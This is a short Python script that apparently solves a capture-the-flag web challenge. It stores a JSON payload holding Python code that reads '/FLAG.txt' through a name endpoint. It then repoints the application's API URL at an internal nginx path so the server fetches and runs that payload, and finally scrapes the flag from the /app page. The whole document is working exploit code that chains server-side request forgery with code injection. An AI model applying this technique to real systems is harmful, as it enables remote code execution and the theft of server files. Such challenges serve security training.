import sys, re, json, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
get = lambda p: urllib.request.urlopen(base + p).read().decode()
# the name endpoint echoes what we store: make it a JSON script, then point the API URL at it
get('/name/set?name=' + urllib.parse.quote(json.dumps({'script': "open('/FLAG.txt').read()"})))
get('/api/set?url=' + urllib.parse.quote('http://nginx/name'))
body = get('/app')
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
